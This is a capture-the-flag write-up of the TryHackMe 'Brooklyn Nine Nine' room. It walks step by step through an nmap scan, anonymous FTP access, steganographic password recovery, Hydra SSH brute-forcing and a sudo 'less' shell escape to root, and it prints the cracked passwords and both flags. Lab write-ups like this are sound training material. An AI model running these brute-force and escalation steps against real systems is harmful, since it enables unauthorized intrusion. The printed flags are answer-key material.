# TryHackMe: Brooklyn Nine Nine Walkthrough

## Target

- Challenge : Brooklyn Nine Nine (TryHackMe (https://tryhackme.com/room/))
- Target IP: 10.48.166.183
- Attacking machine: Kali Linux

## Methodology

1. Enumerate open ports and services with nmap.
2. Enumerate anonymous FTP access and pull down any available files.
3. Inspect retrieved files for hidden clues using steganography tools.
4. Use discovered credentials/wordlist attack to get a valid SSH login.
5. Enumerate the user's privileges (sudo -l) and abuse a misconfigured binary to escalate to root.
6. Capture the user and root flags.

---

## Step 1 — Nmap Scan

Ran an aggressive scan against the target to identify open ports, services, and versions:

```
nmap -A 10.48.166.183
```

Results:

| Port | State | Service | Version |
|------|-------|---------|---------|
| 21/tcp | open | ftp | vsftpd 3.0.3 |
| 22/tcp | open | ssh | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 |
| 80/tcp | open | http | Apache httpd 2.4.29 (Ubuntu) |

Key finding: **Anonymous FTP login is allowed** (`ftp-anon: Anonymous FTP login allowed (FTP code 230)`), and the FTP listing showed a file called `note_to_jake.txt`.

![Nmap scan output](<img width="798" height="782" alt="nmap scan output" src="https://github.com/user-attachments/assets/3ed6eab2-1d04-4401-8ea8-6a32eaf205d8" />
)

---

## Step 2 — Anonymous FTP Access

Connected to the FTP service using anonymous credentials:

```
ftp 10.48.166.183
Name: anonymous
Password: (blank)
```

Login was successful (`230 Login successful`). Listed the directory and downloaded the note:

```
ftp> ls
-rw-r--r--   1 0        0             119 May 17  2020 note_to_jake.txt
ftp> get note_to_jake.txt
```

![FTP anonymous login](<img width="740" height="188" alt="FTP anonymous login" src="https://github.com/user-attachments/assets/abb5fbe7-8735-4376-b778-c9c7b7830ef8" />
)

![FTP directory listing and file transfer](<img width="917" height="382" alt="FTP directory listing and file transfer" src="https://github.com/user-attachments/assets/60008eec-2ab6-4ac3-9e4f-cbb7f9ad2013" />
)

---

## Step 3 — Reading the Note

```
cat note_to_jake.txt
```

**Contents :** A message from Amy warning Jake that his password is too weak and that Holt will be upset if someone hacks into the nine nine hinting at an in Brooklyn 99 theme and that credentials or clues are hidden elsewhere.

![note_to_jake.txt contents](<img width="827" height="125" alt="note_to_jake txt contents" src="https://github.com/user-attachments/assets/5e3083dc-4568-4b6c-be30-e5c0e6480ea5" />
)

---

## Step 4 — Web Enumeration & Steganography

Browsing to http://10.48.166.183 revealed a webpage with a Brooklyn Nine-Nine poster image as a full-page background. Viewing the page source included an HTML comment:

```html
<!-- Have you ever heard of steganography? -->
```

This was a direct hint to extract hidden data from the image brooklyn99.jpg.

![Brooklyn Nine-Nine poster on web page](<img width="942" height="632" alt="Brooklyn Nine-Nine poster on web page" src="https://github.com/user-attachments/assets/3020aade-bd3e-4f34-b267-65db8cf9aea7" />
)

![Page source comment hinting at steganography](<img width="940" height="50" alt="Page source comment hinting at steganography" src="https://github.com/user-attachments/assets/dd66ceb9-fb03-4b5f-8ad8-daf35995e78b" />
)

### Extracting Hidden Data

Used StegSeek to crack the embedded data which is steganographic inside the image using the rockyou wordlist approach built into the tool:

```
stegseek brooklyn99.jpg
```

Result:

```
[i] Found passphrase: "admin"
[i] Original filename: "note.txt"
[i] Extracting to "brooklyn99.jpg.out"
```

Reading the extracted file:

```
cat brooklyn99.jpg.out
```

Contents:
```
Holts Password:
fluffydog12@ninenine
```

![StegSeek extraction output](<img width="917" height="127" alt="StegSeek extraction output" src="https://github.com/user-attachments/assets/0d0c0a94-3bdd-4bf7-a91e-bb81de79ff59" />
)

![Recovered Holt password file](<img width="516" height="121" alt="Recovered Holt password file" src="https://github.com/user-attachments/assets/73cc8234-1be0-4a25-9ec4-0d52a228b00c" />
)

---

## Step 5 — Brute-Forcing SSH Credentials (Jake)

With the username jake already hinted at in the note, used Hydra with the `rockyou.txt` wordlist to brute-force the SSH password for jake:

```
hydra -l jake -P /usr/share/wordlists/rockyou.txt 10.48.166.183 ssh
```

Result:

```
[22][ssh] host: 10.48.166.183   login: jake   password: 987654321
1 of 1 target successfully completed, 1 valid password found
```

![Hydra output with cracked SSH credentials](<img width="911" height="277" alt="Hydra output with cracked SSH credentials" src="https://github.com/user-attachments/assets/c10055ba-636f-4260-a146-e2ea38ea56fa" />
)

---

## Step 6 — Initial Access via SSH

Logged in via SSH using the cracked credentials:

```
ssh jake@10.48.166.183
Password: 987654321
```

Verified access:

```
jake@brookly_nine_nine:~$ whoami
jake
```

![Successful SSH login as jake](<img width="782" height="255" alt="Successful SSH login as jake" src="https://github.com/user-attachments/assets/d93eab62-fc8e-46cd-b6ac-00cdff5104ce" />
)

---

## Step 7 — User Flag

Enumerated other home directories:

```
jake@brookly_nine_nine:~$ cd ..
jake@brookly_nine_nine:/home$ ls
amy  holt  jake
jake@brookly_nine_nine:/home$ cd holt
jake@brookly_nine_nine:/home/holt$ ls
nano.save  user.txt
jake@brookly_nine_nine:/home/holt$ cat user.txt
ee11cbb19052e40b07aac0ca060c23ee
```

User flag: `ee11cbb19052e40b07aac0ca060c23ee`

![user.txt flag retrieval](<img width="592" height="182" alt="user txt flag retrieval" src="https://github.com/user-attachments/assets/35ae8d9e-1e55-463d-895a-d3868733da7e" />
)

---

## Step 8 — Privilege Escalation

Attempted to access root directly — denied as expected:

```
jake@brookly_nine_nine:/$ cd root
-bash: cd: root: Permission denied
```

Checked sudo privileges for the current user:

```
jake@brookly_nine_nine:/$ sudo -l
```

Result:

```
User jake may run the following commands on brookly_nine_nine:
    (ALL) NOPASSWD: /usr/bin/less
```

jake can run /usr/bin/less as root with no password required. According to GTFOBins, less can be abused to spawn a shell, since it supports running shell commands while paging through a file.

### Exploitation

Opened a file with less via sudo then from within the pager used the ! command to drop into a shell:

```
!/bin/sh
```

This spawned a root shell.

![Permission denied accessing /root](<img width="703" height="32" alt="Permission denied accessing root" src="https://github.com/user-attachments/assets/1abc1d69-ef13-45c4-8de9-b38698380d29" />
)

![sudo -l output showing NOPASSWD on /usr/bin/less](<img width="910" height="112" alt="sudo -l output" src="https://github.com/user-attachments/assets/d4440392-3544-4436-8bf3-a8320ecbbd6a" />
)

![GTFOBins exploitation via less to spawn a root shell](<img width="718" height="808" alt="gtobins" src="https://github.com/user-attachments/assets/49048106-6ca9-4045-9f7f-8eb13d77a709" />
)

---

## Step 9 — Root Flag

Confirmed root access and retrieved the final flag:

```
# whoami
root
# cd /root
# ls
root.txt
# cat root.txt
```

Contents:

```
-- Creator : Fsociety2006 --
Congratulations in rooting Brooklyn Nine Nine
Here is the flag: 63a9f0ea7bb98050796b649e85481845

Enjoy!!
```

Root flag: 63a9f0ea7bb98050796b649e85481845

![Root shell and root.txt flag](<img width="916" height="263" alt="Root shell and root txt flag" src="https://github.com/user-attachments/assets/a3be3def-bf13-4351-a1a0-2cb10f9a2c9c" />
)

---

## Summary

| Stage | Technique |
|-------|-----------|
| Reconnaissance | nmap -A service/version scan |
| Initial foothold | Anonymous FTP + steganography (StegSeek) to recover credentials |
| Credential access | Hydra brute-force of SSH password for jake |
| User access | SSH login as jake |
| Privilege escalation | Misconfigured sudo NOPASSWD rule on /usr/bin/less (GTFOBins shell escape) |
| Impact | Full root compromise, both user and root flags captured |

Flags:
- User: ee11cbb19052e40b07aac0ca060c23ee
- Root: 63a9f0ea7bb98050796b649e85481845

---

## References

- Nandana Ajilal, ["Brooklyn Nine Nine Walkthrough, From Enumeration to Root (TryHackMe)"](https://medium.com/@nandanaajilal/brooklyn-nine-nine-walkthrough-from-enumeration-to-root-tryhackme-by-nandana-ajilal-e45d07c38f51 is used as a reference while working through this challenge.
- GTFOBins
- [TryHackMe](https://tryhackme.com/) — Brooklyn Nine Nine room
